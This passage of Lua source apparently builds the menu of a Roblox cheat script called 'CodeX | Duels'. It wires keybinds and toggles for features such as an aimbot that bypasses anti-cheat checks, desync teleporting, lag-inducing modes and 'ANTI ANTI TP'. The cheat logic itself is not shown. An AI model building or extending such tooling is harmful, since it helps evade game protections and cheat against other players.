                backgroundIndex=index
            else
                return
            end
            applyBackgroundImage()
            refreshBackgroundSelection()
            saveConfig()
        end
        local function addBackgroundTile(index,name,image)
            local layoutIndex=index
            local col=((layoutIndex-1)%3); local row=math.floor((layoutIndex-1)/3)
            local tile=Instance.new("ImageButton",backgroundsPage)
            tile.Size=UDim2.new(1/3,-10,0,64); tile.Position=UDim2.new(col/3,7,0,42+row*72)
            tile.BackgroundColor3=Color3.fromRGB(5,5,7); tile.BorderSizePixel=0
            tile.Image=image or ""; tile.ScaleType=Enum.ScaleType.Crop; tile.ImageTransparency=image and .08 or 1
            tile.AutoButtonColor=false; tile.ZIndex=42
            guiCorner(tile,10)
            local tileStroke=guiStroke(tile,Color3.fromRGB(58,60,74),1); tileStroke.Transparency=.55
            local tileName=Instance.new("TextLabel",tile)
            tileName.Size=UDim2.new(1,0,0,16); tileName.Position=UDim2.new(0,0,1,-16)
            tileName.BackgroundColor3=Color3.fromRGB(5,5,5); tileName.BackgroundTransparency=.18
            tileName.Text=name; tileName.TextColor3=Color3.fromRGB(238,241,250); tileName.Font=Enum.Font.GothamBold; tileName.TextSize=8; tileName.ZIndex=43
            backgroundRefs[#backgroundRefs+1]={index=index,stroke=tileStroke}
            tile.MouseButton1Click:Connect(function() chooseBackground(index) end)
        end
        for index,option in ipairs(BACKGROUND_OPTIONS) do
            addBackgroundTile(index,option.name,option.image)
        end
        local backgroundRows=math.ceil(#BACKGROUND_OPTIONS/3)
        local backgroundsNote=Instance.new("TextLabel",backgroundsPage)
        backgroundsNote.Size=UDim2.new(1,-14,0,28); backgroundsNote.Position=UDim2.fromOffset(7,42+backgroundRows*72+8); backgroundsNote.BackgroundTransparency=1
        backgroundsNote.Text="Select an image background"; backgroundsNote.TextColor3=Color3.fromRGB(120,123,140); backgroundsNote.Font=Enum.Font.Gotham; backgroundsNote.TextSize=9; backgroundsNote.ZIndex=42
        backgroundsPage.CanvasSize=UDim2.fromOffset(0,42+backgroundRows*72+45)
        refreshBackgroundSelection()

        _GACC.refreshBackgroundSelection=refreshBackgroundSelection

        local bindSpecs={
            {"Hide GUI","guiHide"},{"Carry Mode","carryMode"},{"Lagger Mode","laggerToggle"},{"Bat Aimbot","circle"},{"Aimbot V2 [ Bypass Anti Bat ]","aimbotV2"},
            {"Bat Desync TP","batDesyncTp"},{"Auto Left","autoLeft"},{"Auto Right","autoRight"},{"Drop Brainrot","dropBrainrot"},{"TP Down","tpDown"},{"Insta Reset","instaReset"},{"Shift Lock","shiftLock"},
        }
        local function buildBindPage(pageName,title,keyMap,inputType)
            local page=makeSettingsPage(pageName)
            addCategoryHeader(page,pageName,0)
            local clearHint=Instance.new("TextLabel",page)
            clearHint.Size=UDim2.new(1,-12,0,14);clearHint.BackgroundTransparency=1
            clearHint.Text=title.."  •  Press BACKSPACE or DELETE while listening to set NONE"
            clearHint.TextColor3=Color3.fromRGB(122,125,145);clearHint.Font=Enum.Font.Gotham;clearHint.TextSize=8;clearHint.TextXAlignment=Enum.TextXAlignment.Left;clearHint.LayoutOrder=1;clearHint.ZIndex=42
            local layout=Instance.new("UIListLayout",page); layout.SortOrder=Enum.SortOrder.LayoutOrder; layout.Padding=UDim.new(0,5)
            local padding=Instance.new("UIPadding",page); padding.PaddingLeft=UDim.new(0,4); padding.PaddingRight=UDim.new(0,4); padding.PaddingTop=UDim.new(0,4); padding.PaddingBottom=UDim.new(0,16)
            for order,spec in ipairs(bindSpecs) do addKeybindRow(page,spec[1],spec[2],order+1,keyMap,inputType) end
            layout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function() page.CanvasSize=UDim2.new(0,0,0,layout.AbsoluteContentSize.Y+24) end)
            task.defer(function() page.CanvasSize=UDim2.new(0,0,0,layout.AbsoluteContentSize.Y+24) end)
        end
        buildBindPage("KEYBOARD","KEYBOARD BINDS",Keys,Enum.UserInputType.Keyboard)
        buildBindPage("CONTROLLER","CONTROLLER BINDS",_GACC.ControllerKeys,Enum.UserInputType.Gamepad1)

        -- Main-rail Settings and Misc tabs. Settings owns the background
        -- selector followed by all keyboard and controller binding slots.
        local integratedSettingsPage=CategoryRefs.contents["Actions"]
        if integratedSettingsPage then
            local quickDisconnectSection=mkSection(integratedSettingsPage,"QUICK DISCONNECT",0)
            local quickDisconnectEnabled=false
            local floatingDisconnectButton=nil
            local function setQuickDisconnectEnabled(on)
                quickDisconnectEnabled=on==true
                if floatingDisconnectButton then
                    floatingDisconnectButton:Destroy()
                    floatingDisconnectButton=nil
                end
                if not quickDisconnectEnabled then return end
                local button=Instance.new("TextButton",GuiHub)
                button.Name="QuickDisconnectButton"
                button.Size=UDim2.fromOffset(50,50)
                button.Position=UDim2.new(.01,0,.01,0)
                button.BackgroundColor3=Color3.fromRGB(0,0,0)
                button.BorderSizePixel=0;button.Text="Disconnect"
                button.TextColor3=Color3.fromRGB(255,255,255)
                button.Font=Enum.Font.GothamBlack;button.TextSize=9
                button.AutoButtonColor=false;button.Active=true
                button.Draggable=true;button.ZIndex=100
                guiCorner(button,25)
                local stroke=guiStroke(button,Color3.fromRGB(255,255,255),2)
                stroke.Transparency=0
                floatingDisconnectButton=button
                local mouseDownPos=nil
                button.MouseButton1Down:Connect(function()
                    mouseDownPos=UserInputService:GetMouseLocation()
                end)
                button.MouseButton1Up:Connect(function()
                    if not mouseDownPos then return end
                    local distance=(UserInputService:GetMouseLocation()-mouseDownPos).Magnitude
                    mouseDownPos=nil
                    if distance<5 then
                        button.Text="Disconnected"
                        task.wait(.1)
                        game:Shutdown()
                    end
                end)
            end
            addToggleRow(quickDisconnectSection,"Quick Disconnect Button",quickDisconnectEnabled,1,nil,function(on)
                setQuickDisconnectEnabled(on)
            end)

            local backgroundNames={}
            for _,option in ipairs(BACKGROUND_OPTIONS) do
                table.insert(backgroundNames,option.name)
            end
            local selectedBackground=BACKGROUND_OPTIONS[backgroundIndex] and BACKGROUND_OPTIONS[backgroundIndex].name or BACKGROUND_OPTIONS[1].name
            if backgroundEnabled and BACKGROUND_OPTIONS[backgroundIndex] then
                selectedBackground=BACKGROUND_OPTIONS[backgroundIndex].name
            end
            local backgroundsSection=mkSection(integratedSettingsPage,"BACKGROUNDS",1)
            local backgroundRow=Instance.new("Frame",backgroundsSection)
            backgroundRow.Size=UDim2.new(1,0,0,42);backgroundRow.LayoutOrder=1
            backgroundRow.BackgroundColor3=Color3.fromRGB(11,11,17)
            backgroundRow.BackgroundTransparency=.25;backgroundRow.BorderSizePixel=0
            guiCorner(backgroundRow,6);addSlotOutline(backgroundRow)
            local backgroundAccent=Instance.new("Frame",backgroundRow)
            backgroundAccent.Size=UDim2.fromOffset(3,22);backgroundAccent.Position=UDim2.new(0,0,.5,-11)
            backgroundAccent.BackgroundColor3=_ACC.accent;backgroundAccent.BackgroundTransparency=.15
            backgroundAccent.BorderSizePixel=0;guiCorner(backgroundAccent,2)
            local backgroundTitle=Instance.new("TextLabel",backgroundRow)
            backgroundTitle.Size=UDim2.fromOffset(76,42);backgroundTitle.Position=UDim2.fromOffset(12,0)
            backgroundTitle.BackgroundTransparency=1;backgroundTitle.Text="GUI Background"
            backgroundTitle.TextColor3=Color3.fromRGB(210,210,225);backgroundTitle.TextSize=9
            backgroundTitle.Font=Enum.Font.GothamBold;backgroundTitle.TextXAlignment=Enum.TextXAlignment.Left
            table.insert(_themeSlotTextRefs,backgroundTitle)

            local selector=Instance.new("Frame",backgroundRow)
            selector.Size=UDim2.new(1,-102,0,26);selector.Position=UDim2.new(0,92,.5,-13)
            selector.BackgroundTransparency=1
            local backgroundLeft=Instance.new("TextButton",selector)
            backgroundLeft.Size=UDim2.fromOffset(24,26);backgroundLeft.BackgroundColor3=_ACC.accentBg
            backgroundLeft.BackgroundTransparency=.18;backgroundLeft.BorderSizePixel=0
            backgroundLeft.Text="‹";backgroundLeft.TextColor3=_ACC.accent
            backgroundLeft.TextSize=20;backgroundLeft.Font=Enum.Font.GothamBold;guiCorner(backgroundLeft,7)
            local backgroundPreview=Instance.new("ImageLabel",selector)
            backgroundPreview.Size=UDim2.new(1,-56,1,0);backgroundPreview.Position=UDim2.fromOffset(28,0)
            backgroundPreview.BackgroundColor3=Color3.fromRGB(7,8,12);backgroundPreview.BackgroundTransparency=.1
            backgroundPreview.BorderSizePixel=0;backgroundPreview.ScaleType=Enum.ScaleType.Crop
            backgroundPreview.Image=backgroundEnabled and BACKGROUND_OPTIONS[backgroundIndex]
                and BACKGROUND_OPTIONS[backgroundIndex].image or ""
            backgroundPreview.ImageTransparency=backgroundEnabled and .18 or 1
            backgroundPreview.ClipsDescendants=true;guiCorner(backgroundPreview,6)
            local backgroundName=Instance.new("TextLabel",selector)
            backgroundName.Size=UDim2.new(1,-52,1,0);backgroundName.Position=UDim2.fromOffset(26,0)
            backgroundName.BackgroundTransparency=1;backgroundName.Text=selectedBackground
            backgroundName.TextColor3=_ACC.accent;backgroundName.TextSize=8
            backgroundName.Font=Enum.Font.GothamBold;backgroundName.TextXAlignment=Enum.TextXAlignment.Center
            backgroundName.TextTruncate=Enum.TextTruncate.AtEnd;backgroundName.ZIndex=2
            local backgroundRight=Instance.new("TextButton",selector)
            backgroundRight.Size=UDim2.fromOffset(24,26);backgroundRight.AnchorPoint=Vector2.new(1,0)
            backgroundRight.Position=UDim2.new(1,0,0,0);backgroundRight.BackgroundColor3=_ACC.accentBg
            backgroundRight.BackgroundTransparency=.18;backgroundRight.BorderSizePixel=0
            backgroundRight.Text="›";backgroundRight.TextColor3=_ACC.accent
            backgroundRight.TextSize=20;backgroundRight.Font=Enum.Font.GothamBold;guiCorner(backgroundRight,7)
            local backgroundLeftStroke=guiStroke(backgroundLeft,_ACC.accentDark,1)
            local backgroundRightStroke=guiStroke(backgroundRight,_ACC.accentDark,1)

            local backgroundSelectorIndex=1
            if backgroundEnabled and BACKGROUND_OPTIONS[backgroundIndex] then
                backgroundSelectorIndex=backgroundIndex
            end
            local function stepBackground(direction)
                local count=#BACKGROUND_OPTIONS
                backgroundSelectorIndex=((backgroundSelectorIndex-1+direction)%count)+1
                chooseBackground(backgroundSelectorIndex)
                backgroundName.Text=BACKGROUND_OPTIONS[backgroundSelectorIndex].name
                backgroundPreview.Image=BACKGROUND_OPTIONS[backgroundSelectorIndex].image
                backgroundPreview.ImageTransparency=.18
            end
            backgroundLeft.MouseButton1Click:Connect(function() stepBackground(-1) end)
            backgroundRight.MouseButton1Click:Connect(function() stepBackground(1) end)
            backgroundLeft.MouseEnter:Connect(function() tw(backgroundLeft,{BackgroundColor3=_ACC.accentHover}) end)
            backgroundLeft.MouseLeave:Connect(function() tw(backgroundLeft,{BackgroundColor3=_ACC.accentBg}) end)
            backgroundRight.MouseEnter:Connect(function() tw(backgroundRight,{BackgroundColor3=_ACC.accentHover}) end)
            backgroundRight.MouseLeave:Connect(function() tw(backgroundRight,{BackgroundColor3=_ACC.accentBg}) end)
            table.insert(_themeExtRefs,{callback=function(thm)
                pcall(function()
                    backgroundAccent.BackgroundColor3=thm.accent
                    backgroundLeft.BackgroundColor3=thm.accentBg
                    backgroundRight.BackgroundColor3=thm.accentBg
                    backgroundLeft.TextColor3=thm.accent
                    backgroundRight.TextColor3=thm.accent
                    backgroundName.TextColor3=thm.accent
                    backgroundLeftStroke.Color=thm.accentDark
                    backgroundRightStroke.Color=thm.accentDark
                end)
            end})

            local panelsSection=mkSection(integratedSettingsPage,"PANNELS",2)
            local quickPanelsRow=Instance.new("Frame",panelsSection)
            quickPanelsRow.Name="QuickPanelsRow"
            quickPanelsRow.Size=UDim2.new(1,0,0,36);quickPanelsRow.LayoutOrder=2
            quickPanelsRow.BackgroundTransparency=1;quickPanelsRow.BorderSizePixel=0
            local quickPanelLayout=Instance.new("UIListLayout",quickPanelsRow)
            quickPanelLayout.FillDirection=Enum.FillDirection.Horizontal
            quickPanelLayout.HorizontalAlignment=Enum.HorizontalAlignment.Center
            quickPanelLayout.VerticalAlignment=Enum.VerticalAlignment.Center
            quickPanelLayout.SortOrder=Enum.SortOrder.LayoutOrder
            quickPanelLayout.Padding=UDim.new(0,5)
            local quickPanelNames={"ANTI ANTI TP","PING LAGGER"}
            for order,name in ipairs(quickPanelNames) do
                local button=Instance.new("TextButton",quickPanelsRow)
                button.Name=name:gsub("%s+","").."Button"
                button.Size=UDim2.new(1/2,-3,0,32);button.LayoutOrder=order
                button.BackgroundColor3=Color3.fromRGB(7,7,9);button.BackgroundTransparency=.05
                button.BorderSizePixel=0;button.AutoButtonColor=false
                button.Text=name;button.TextColor3=Color3.fromRGB(255,255,255)
                button.Font=Enum.Font.GothamBlack;button.TextSize=9
                guiCorner(button,7)
                local buttonStroke=guiStroke(button,Color3.fromRGB(255,255,255),1)
                buttonStroke.Transparency=.28
                button.MouseEnter:Connect(function()
                    tw(button,{BackgroundColor3=Color3.fromRGB(255,255,255),TextColor3=Color3.fromRGB(0,0,0)})
                end)
                button.MouseLeave:Connect(function()
                    tw(button,{BackgroundColor3=Color3.fromRGB(7,7,9),TextColor3=Color3.fromRGB(255,255,255)})
                end)
            end

            local guiSettingsSection=mkSection(integratedSettingsPage,"GUI SETTINGS",3)
            local _,lockGuiVisual=addToggleRow(guiSettingsSection,"Lock GUI",guiLocked,1,nil,function(on)
                guiLocked=on==true
                if _GACC.refreshGuiLock then _GACC.refreshGuiLock() end
                saveConfig()
            end)
            _GACC.lockGuiVisual=lockGuiVisual
            addStepperRow(guiSettingsSection,"GUI Scale",guiScaleValue,2,function(value)
                guiScaleValue=value
                if _GACC.applyGuiScale then _GACC.applyGuiScale() end
                saveConfig()
            end,.5,1.5)
            addStepperRow(guiSettingsSection,"Progress Bar Size",progressBarScaleValue,3,function(value)
                progressBarScaleValue=value
                if _GACC.applyProgressBarScale then _GACC.applyProgressBarScale() end
                saveConfig()
            end,.5,1.5)
            addToggleRow(guiSettingsSection,"Intro",introSoundEnabled,4,nil,function(on)
                introSoundEnabled=on==true
                saveConfig()
            end)
            local introSongOptions={"Song 1","Song 2","Song 3","Song 4","Song 5","Song 6"}
            introSongIndex=math.clamp(introSongIndex,1,#introSongOptions)
            addCycleButtonRow(guiSettingsSection,"Intro Song",introSongOptions,introSongIndex,5,function(index)
                introSongIndex=index
                saveConfig()
            end)

            local keyboardSection=mkSection(integratedSettingsPage,"KEYBOARD BINDS",4)
            for order,spec in ipairs(bindSpecs) do
                addKeybindRow(
                    keyboardSection,
                    spec[1],
                    spec[2],
                    order,
                    Keys,
                    Enum.UserInputType.Keyboard
                )
            end

            local controllerSection=mkSection(integratedSettingsPage,"CONTROLLER BINDS",5)
            for order,spec in ipairs(bindSpecs) do
                addKeybindRow(
                    controllerSection,
                    spec[1],
                    spec[2],
                    order,
                    _GACC.ControllerKeys,
                    Enum.UserInputType.Gamepad1
                )
            end
        end

        table.insert(_themeExtRefs,{callback=function(thm)
            panelStroke.Color=thm.accentDark
            for _,page in pairs(pages) do page.ScrollBarImageColor3=thm.accent end
            refreshBackgroundSelection()
            selectSettingsPage("BACKGROUNDS")
        end})
        selectSettingsPage("BACKGROUNDS")
    end

    
    do
    local vi=CategoryRefs.contents["Visuals"]

    do local b=mkSection(vi,"AURAS",1)
    addToggleRow(b,"White Balls Aura",blueBallsAuraEnabled,1,nil,function(on)
        setBlueBallsAura(on)
        saveConfig()
    end)
    addToggleRow(b,"Black Balls Aura",blackBallsAuraEnabled,2,nil,function(on)
        setBlackBallsAura(on)
        saveConfig()
    end)
    addToggleRow(b,"Green Flame Horns",greenHornAuraEnabled,3,nil,function(on)
        HornAura.set("green",on)
        saveConfig()
    end)
    addToggleRow(b,"Poision Horns",voidHornAuraEnabled,4,nil,function(on)
        HornAura.set("void",on)
        saveConfig()
    end)
    addToggleRow(b,"Pink Flame Horns",pinkHornAuraEnabled,5,nil,function(on)
        HornAura.set("pink",on)
        saveConfig()
    end)
    addToggleRow(b,"Red Horns",infernoHornAuraEnabled,6,nil,function(on)
        HornAura.set("inferno",on)
        saveConfig()
    end)
    local batSkinOptions={"NONE","GALAXY","BLACK SWORD","CODEX KATANA","FROST SWORD","CODEX KNIFE","GREEN SWORD"}
    local batSkinIndex=table.find(batSkinOptions,codexBatSkin) or 1
    addCycleButtonRow(b,"CodeX Bat Skin",batSkinOptions,batSkinIndex,7,function(index)
        applyCodeXBatSkin(batSkinOptions[index])
        saveConfig()
    end)
    end

    do local b=mkSection(vi,"AVATAR",2)
    local packNames={}; for name in pairs(_GACC.extras.packs) do table.insert(packNames,name) end; table.sort(packNames)
    _GACC.extras.addDropdownRow(b,"Tryhard Animations",packNames,_GACC.extras.getPack(),1,function(name)
        _GACC.extras.setPack(name,false); task.spawn(function() _GACC.extras.applyPack(name) end); saveConfig()
    end)
    addToggleRow(b,"Headless",_GACC.extras.getHeadless(),2,nil,function(on) _GACC.extras.setHeadless(on,LP.Character); saveConfig() end)
    addToggleRow(b,"Korblox",_GACC.extras.getKorblox(),3,nil,function(on) _GACC.extras.setKorblox(on,LP.Character); saveConfig() end)
    end

    do local b=mkSection(vi,"SKY",0)
    local skyThemeIndex=1
    for index,name in ipairs(SkyOrder) do
        if name==currentSkyTheme then skyThemeIndex=index;break end
    end
    local skyRow=Instance.new("Frame"); skyRow.Size=UDim2.new(1,0,0,42); skyRow.BackgroundColor3=C.row
    skyRow.BackgroundTransparency=0.5; skyRow.BorderSizePixel=0; skyRow.LayoutOrder=1; skyRow.Parent=b
    guiCorner(skyRow,10); addSlotOutline(skyRow)
    local skyLabel=Instance.new("TextLabel",skyRow); skyLabel.Size=UDim2.new(0,74,0,16); skyLabel.Position=UDim2.new(0,12,0,6)
    skyLabel.BackgroundTransparency=1; skyLabel.Text="Sky Theme"; skyLabel.TextColor3=C.text; skyLabel.TextSize=11
    skyLabel.Font=Enum.Font.GothamBold; skyLabel.TextXAlignment=Enum.TextXAlignment.Left
    table.insert(_themeSlotTextRefs,skyLabel)
    local skyControl=Instance.new("Frame",skyRow); skyControl.Size=UDim2.new(0.62,0,0,26)
    skyControl.AnchorPoint=Vector2.new(1,0.5); skyControl.Position=UDim2.new(1,-12,0.5,0)
    skyControl.BackgroundTransparency=1; skyControl.BorderSizePixel=0
    local skyLeft=Instance.new("TextButton",skyControl); skyLeft.Size=UDim2.fromOffset(26,26); skyLeft.Position=UDim2.fromOffset(0,0)
    skyLeft.BackgroundColor3=_ACC.accentBg; skyLeft.BackgroundTransparency=0.18; skyLeft.BorderSizePixel=0
    skyLeft.Text="‹"; skyLeft.TextColor3=_ACC.accent; skyLeft.TextSize=19; skyLeft.Font=Enum.Font.GothamBold
    guiCorner(skyLeft,7); local skyLeftStroke=guiStroke(skyLeft,_ACC.accentDark,1)
    local skyName=Instance.new("TextLabel",skyControl); skyName.Size=UDim2.new(1,-58,1,0); skyName.Position=UDim2.fromOffset(29,0)
    skyName.BackgroundTransparency=1; skyName.TextColor3=_ACC.accent; skyName.TextSize=9; skyName.Font=Enum.Font.GothamBold
    skyName.TextXAlignment=Enum.TextXAlignment.Center; skyName.TextTruncate=Enum.TextTruncate.AtEnd
    local skyRight=Instance.new("TextButton",skyControl); skyRight.Size=UDim2.fromOffset(26,26); skyRight.AnchorPoint=Vector2.new(1,0)
    skyRight.Position=UDim2.new(1,0,0,0); skyRight.BackgroundColor3=_ACC.accentBg; skyRight.BackgroundTransparency=0.18
    skyRight.BorderSizePixel=0; skyRight.Text="›"; skyRight.TextColor3=_ACC.accent; skyRight.TextSize=19; skyRight.Font=Enum.Font.GothamBold
    guiCorner(skyRight,7); local skyRightStroke=guiStroke(skyRight,_ACC.accentDark,1)
    local function refreshSkyTheme()
        currentSkyTheme=SkyOrder[skyThemeIndex] or "Night"
        skyName.Text=currentSkyTheme
    end
    local function chooseSkyTheme(step)
        skyThemeIndex=((skyThemeIndex-1+step)%#SkyOrder)+1
        refreshSkyTheme()
        CandyApplyCustomSky(currentSkyTheme)
        saveConfig()
    end
    skyLeft.MouseButton1Click:Connect(function() chooseSkyTheme(-1) end)
    skyRight.MouseButton1Click:Connect(function() chooseSkyTheme(1) end)
    skyLeft.MouseEnter:Connect(function() tw(skyLeft,{BackgroundColor3=_ACC.accentHover}) end)
    skyLeft.MouseLeave:Connect(function() tw(skyLeft,{BackgroundColor3=_ACC.accentBg}) end)
    skyRight.MouseEnter:Connect(function() tw(skyRight,{BackgroundColor3=_ACC.accentHover}) end)
    skyRight.MouseLeave:Connect(function() tw(skyRight,{BackgroundColor3=_ACC.accentBg}) end)
    table.insert(_themeExtRefs,{callback=function(thm)
        skyLeft.TextColor3=thm.accent; skyRight.TextColor3=thm.accent; skyName.TextColor3=thm.accent
        skyLeft.BackgroundColor3=thm.accentBg; skyRight.BackgroundColor3=thm.accentBg
        skyLeftStroke.Color=thm.accentDark; skyRightStroke.Color=thm.accentDark
    end})
    refreshSkyTheme()
    end

    do local b=mkSection(vi,"VISUAL",3)
    addToggleRow(b,"Anti Lag",antiLagEnabled,1,nil,function(on) if on then enableAntiLag() else disableAntiLag() end;saveConfig() end)
    addToggleRow(b,"Stretch Rez",stretchRezEnabled,2,nil,function(on) if on then enableStretchRez() else disableStretchRez() end;saveConfig() end)
    addToggleRow(b,"Ragdoll GUI",ragdollGuiEnabled,3,nil,function(on) ragdollGuiEnabled=on;saveConfig() end)
    addToggleRow(b,"Minecraft Textures",minecraftTexturesEnabled,4,nil,function(on)
        setMinecraftTextures(on)
        saveConfig()
    end)
    end





    local viFovBody=mkSection(vi,"FOV",4)
    do 
    local fovRow=Instance.new("Frame"); fovRow.Size=UDim2.new(1,0,0,38); fovRow.BackgroundColor3=C.row
    fovRow.BackgroundTransparency=0.5; fovRow.BorderSizePixel=0; fovRow.LayoutOrder=1; fovRow.Parent=viFovBody
    guiCorner(fovRow,10); addSlotOutline(fovRow)
    local fovLbl=Instance.new("TextLabel",fovRow); fovLbl.Size=UDim2.new(0.5,0,0,16); fovLbl.Position=UDim2.new(0,12,0,6)
    fovLbl.BackgroundTransparency=1; fovLbl.Text="FOV"; fovLbl.TextColor3=C.text; fovLbl.TextSize=11; fovLbl.Font=Enum.Font.GothamBold; fovLbl.TextXAlignment=Enum.TextXAlignment.Left
    local fovBtn=Instance.new("TextButton",fovRow); fovBtn.Size=UDim2.new(0,52,0,22)
    fovBtn.AnchorPoint=Vector2.new(1,0.5); fovBtn.Position=UDim2.new(1,-12,0.5,0); fovBtn.AutomaticSize=Enum.AutomaticSize.X
    fovBtn.BackgroundColor3=_ACC.accentBg; fovBtn.BackgroundTransparency=0.3; fovBtn.BorderSizePixel=0
    fovBtn.Text=tostring(fovValue); fovBtn.TextColor3=_ACC.accent
    table.insert(_themeActBtns,fovBtn); fovBtn.TextSize=11; fovBtn.Font=Enum.Font.GothamBold; guiCorner(fovBtn,5)
    do local fovBtnPad=Instance.new("UIPadding",fovBtn); fovBtnPad.PaddingLeft=UDim.new(0,10); fovBtnPad.PaddingRight=UDim.new(0,10) end
    fovBtn.MouseButton1Click:Connect(function()
        fovIndex=fovIndex%#fovOptions+1; fovValue=fovOptions[fovIndex]; fovBtn.Text=tostring(fovValue); applyFOV(); saveConfig()
    end)
    fovBtn.MouseEnter:Connect(function() tw(fovBtn,{BackgroundTransparency=0.05}); tw(fovBtn,{BackgroundColor3=_ACC.accentHover}) end)
    fovBtn.MouseLeave:Connect(function() tw(fovBtn,{BackgroundTransparency=0.3}); tw(fovBtn,{BackgroundColor3=_ACC.accentBg}) end)
    local hov3=Instance.new("TextButton",fovRow); hov3.Size=UDim2.new(1,0,1,0); hov3.BackgroundTransparency=1; hov3.Text=""; hov3.ZIndex=0
    hov3.MouseEnter:Connect(function() tw(fovRow,{BackgroundTransparency=0.05}); tw(fovRow,{BackgroundColor3=_slotHoverColor()}) end)
    hov3.MouseLeave:Connect(function() tw(fovRow,{BackgroundTransparency=0.5}); tw(fovRow,{BackgroundColor3=C.row}) end)
    end 


    end 

    
    UIS.InputBegan:Connect(function(inp,gp)
        -- CodeXCC input gate: keyboard ignores game-processed input and
        -- focused text fields; every Gamepad1–Gamepad8 input is accepted.
        local isGamepad=isGamepadInput(inp)
        if inp.UserInputType==Enum.UserInputType.Keyboard and (gp or UIS:GetFocusedTextBox()) then return end
        if not isGamepad and inp.UserInputType~=Enum.UserInputType.Keyboard then return end
        if not isBindableInput(inp) then return end
        if _anyKeyListening or ((_GACC.blockBindInputUntil or 0)>tick()) then return end
        local keyCode=inp.KeyCode
        if codeXKeybindMatch(CodeXKeybinds.shiftLock,keyCode) then
            ShiftLock.toggle()
        elseif codeXKeybindMatch(CodeXKeybinds.guiHide,keyCode) then
            if GuiRefs.outer then
                GuiRefs.outer.Visible=not GuiRefs.outer.Visible
            end
        elseif codeXKeybindMatch(CodeXKeybinds.carryMode,keyCode) then toggleCarryMode();saveConfig()
        elseif codeXKeybindMatch(CodeXKeybinds.laggerToggle,keyCode) then toggleLaggerMode();saveConfig()
        elseif codeXKeybindMatch(CodeXKeybinds.circle,keyCode) then
            if not autoBatEnabled and _GACC.safeBlocked() then if autoBatSetVisual then autoBatSetVisual(false) end;return end
            autoBatEnabled=not autoBatEnabled
            if autoBatEnabled then
                if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end end
                if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
                startBatAimbot()
            else stopBatAimbot() end
            if autoBatSetVisual then autoBatSetVisual(autoBatEnabled) end
            if mobBtnRefs.autoBat then mobBtnRefs.autoBat(autoBatEnabled) end
            saveConfig()
        elseif codeXKeybindMatch(CodeXKeybinds.aimbotV2,keyCode) then
            if not aimbotV2Enabled and _GACC.safeBlocked() then
                if aimbotV2SetVisual then aimbotV2SetVisual(false) end
                return
            end
            aimbotV2Enabled=not aimbotV2Enabled
            if aimbotV2Enabled then
                if not startAimbotV2() then aimbotV2Enabled=false end
            elseif stopAimbotV2 then
                stopAimbotV2()
            end
            if aimbotV2SetVisual then aimbotV2SetVisual(aimbotV2Enabled) end
            saveConfig()
        elseif codeXKeybindMatch(CodeXKeybinds.batDesyncTp,keyCode) then
            if not batDesyncTpEnabled and _GACC.safeBlocked() then if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;return end
            batDesyncTpEnabled=not batDesyncTpEnabled
            if batDesyncTpEnabled then
                if autoBatEnabled then autoBatEnabled=false;stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
                if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
                startBatDesyncTp()
            else stopBatDesyncTp() end
            if batDesyncTpSetVisual then batDesyncTpSetVisual(batDesyncTpEnabled) end
            saveConfig()
        elseif codeXKeybindMatch(CodeXKeybinds.dropBrainrot,keyCode) then runDrop()
        elseif codeXKeybindMatch(CodeXKeybinds.tpDown,keyCode) then runTPFloor()
        elseif codeXKeybindMatch(CodeXKeybinds.instaReset,keyCode) then cursedInstaReset()
        elseif codeXKeybindMatch(CodeXKeybinds.autoLeft,keyCode) then
            if not autoLeftEnabled and _GACC.safeBlocked() then if autoLeftSetVisual then autoLeftSetVisual(false) end;return end
            if autoLeftEnabled then
                autoLeftEnabled=false; stopAutoLeft()
            else
                if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
                if autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
                if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
                if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
                autoLeftEnabled=true; startAutoLeft()
            end
            if autoLeftSetVisual then autoLeftSetVisual(autoLeftEnabled) end
            if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(autoLeftEnabled) end
        elseif codeXKeybindMatch(CodeXKeybinds.autoRight,keyCode) then
            if not autoRightEnabled and _GACC.safeBlocked() then if autoRightSetVisual then autoRightSetVisual(false) end;return end
            if autoRightEnabled then
                autoRightEnabled=false; stopAutoRight()
            else
                if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
                if autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
                if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
                if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
                autoRightEnabled=true; startAutoRight()
            end
            if autoRightSetVisual then autoRightSetVisual(autoRightEnabled) end
            if mobBtnRefs.autoRight then mobBtnRefs.autoRight(autoRightEnabled) end
        end
    end)
    end) 
-- CodeX | Duels UI build.
    
    -- Reapply the persisted visual choices after every GUI surface has been
    -- created, so the last theme and background win over construction defaults.
    task.defer(function()
        if applyColorTheme then applyColorTheme(currentColorTheme) end
        applyBackgroundImage()
    end)
    
end
_buildGuiScope();

(function()
